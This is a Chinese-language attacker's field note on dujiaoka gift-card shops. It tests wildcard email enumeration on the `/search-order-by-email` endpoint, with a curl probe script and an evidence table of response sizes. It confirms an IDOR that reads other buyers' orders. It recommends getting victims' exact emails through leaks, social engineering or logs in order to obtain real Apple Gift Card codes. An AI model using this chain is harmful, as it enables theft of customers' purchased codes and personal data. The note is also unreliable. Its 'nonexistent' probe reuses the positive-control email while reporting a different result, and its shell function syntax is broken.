# dujiaoka 查单链 email 精确匹配 → 通配/子串枚举不成立（阴性口径）

## 结论先说
`POST /search-order-by-email` 的 `email` 参数在 dujiaoka（原版/姊妹站）是**精确等值匹配**（`WHERE email = ?`），
**没有 LIKE 语义**：`%`、`%@target41.example.com`、`target41.example.com` 与「不存在的邮箱」回显**逐字节一致**（同一空态页），无任何尺寸/文案差异 → 无枚举 oracle。

由此得出两条实际影响：
1. **不能**用通配/子串枚举出真实买家邮箱。acg-faka（异次元发卡）族上成立的
 「`keywords` 走 `LIKE '%kw%'` 拉全站订单」打法，**搬到 dujiaoka 系不成立**——别浪费时间。
2. **结构性澄清**：同站 IDOR（`/search-order-by-email` 省略 `search_pwd` 即免归属校验读他人订单，见同站 #678/#680）**本身是成立的**。
 「IDOR 成立却取不到品牌卡真码」的根因是**拿不到任一精确的真实买家邮箱**（而单号 order_sn 又是 16 位高熵不可枚举），
 **不是 IDOR 无效**。一旦通过其他渠道（他站泄露、社工、买家自曝、日志）拿到精确邮箱，即可直读该邮箱名下的已完成订单凭证区。
 （该站在售 Apple Gift Card 为自动发货兑换凭证型，命中正确邮箱即可能拿到真兑换码。）

## 前置条件
- 匿名即可，无需账号 / 邮箱所有权。
- 需要一次同源 CSRF：`GET /order-search` 取 `_token` + cookie jar。
- 直连站加 `--noproxy '*'`（本地代理 fake-ip 会劫持域名直连导致超时）。
- 固定同一 UA、同一 cookie jar、同一 `_token` 做全部对照组（否则尺寸差异可能来自 token/session 变化，结论不可靠）。

## 复现步骤（五组对照，只读、零写）
```bash
T=https://TARGET
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.145 Safari/537.36'
D=/tmp/dj_enum_neg; mkdir -p $D

# 0) 取一次性 _token + 同源 cookie
curl -ks --noproxy '*' -A "$UA" -c $D/cj.txt "$T/order-search" -o $D/os.html
TOKEN=$(grep -o 'name="_token" value="[^"]*"' $D/os.html | head -1 | sed 's/.*value="//;s/"//')
echo "TOKEN=$TOKEN"

probe{ # $1=label $2=email
 curl -ks --noproxy '*' -A "$UA" -b $D/cj.txt -c $D/cj.txt \
 "$T/search-order-by-email" \
 --data-urlencode "_token=$TOKEN" --data-urlencode "email=$2" \
 -o "$D/r_$1.html" -w "[$1] http=%{http_code} size=%{size_download}B\n"
 grep -o '订单号：[A-Z0-9]*' "$D/r_$1.html" | head
 grep -o '没有找到订单信息' "$D/r_$1.html" | head -1
}

# 1) 正向基线：已知有单的邮箱（命中证明接口/判别力正常）
probe test_qq_com 'test@example.com'
# 2) LIKE 通配
probe wildcard '%'
# 3) 子串
probe substr_dom '%@target41.example.com'
probe substr_bare 'target41.example.com'
# 4) 阴性对照：不存在邮箱
probe nonexistent 'test@example.com'

# 5) 汇总尺寸，判是否全一致
for f in $D/r_*.html; do printf '%8s %s\n' "$(wc -c <"$f")" "$(basename $f)"; done
```

## 判据
- **无 LIKE / 无 oracle**：`%`、`%@target41.example.com`、`target41.example.com`、`nobody@…` 四组 `size_download` **完全相同**（本例 4262B），
 且正文同为「没有找到订单信息」→ 精确等值匹配，空态不可区分，**无枚举能力**。
- **接口可判别（正对照）**：`email=test@example.com` → 尺寸明显不同（本例 10770B），正文列出订单号（16 位）→ 匹配是精确命中，非通配。
- 若 `%` 组尺寸**大于**空态、或列出了「全部订单」→ 说明该站变体改成了 `LIKE`，本结论对该站不适用，可改走正常枚举（参照 acg-faka `keywords` 打法）。

## 失败/误判常见原因
- **尺寸差 ≠ 通配生效**：只改 email 但每次重新取 `_token`/换 session，空态页尺寸会漂移 → 必须**同一 cookie jar + 同一 token** 跑完全部对照。
- **只测一次 `%` 就下结论**：`%` 若恰好被框架转义成字面量也可能为空；务必同时测子串与不存在邮箱三者一致，才能排除「单点转义巧合」。
- **把「空回」当漏洞不成立**：空回只说明该确切邮箱名下无单，IDOR 通道可能仍成立（#678 即此情形），别据此判死。
- **误以为 IDOR 失效**：本站 IDOR 成立、卡点是**缺精确邮箱**；转面方向是「获取真实买家邮箱」（他站泄露/社工/后台/DB/日志），而非继续在通配上试。
- 直连超时：漏加 `--noproxy '*'`。
- POST 419 Page Expired：cookie 或 token 未同源 / 漏带 cookie jar。

## 证据（本次）
同一 `_token` + 同一 cookie jar，2026-11-11 直连实测：
| 组 | email | HTTP | size | 回显 |
|-|-|-|-|-|
| 正对照 | `test@example.com` | 200 | 10770B | 3 单 VGSD0EZUR6LS1MQZ / S7XWRJJZKBFQ6HZZ / E9CVF6MXBIQNFFPM |
| 通配 | `%` | 200 | 4262B | 没有找到订单信息 |
| 子串 | `%@target41.example.com` | 200 | 4262B | 同上 |
| 子串 | `target41.example.com` | 200 | 4262B | 同上 |
| 不存在 | `test@example.com` | 200 | 4262B | 同上 |

三方（通配/子串/不存在）完全一致 → 精确等值、无 oracle。

## 对同类站的处置建议
- 打 dujiaoka 系先跑本节五组对照定性「有没有 LIKE 枚举能力」，一次定性，别反复试通配。
- 无 LIKE 时：查数据库/后台/日志、或从别处拿精确买家邮箱，再回 IDOR 链读凭证（见同站 #680 / 原版 #580、#582、#588）。
- 有 LIKE 时（acg-faka `keywords` 变体）：走批量枚举，参照 #579 / #566。
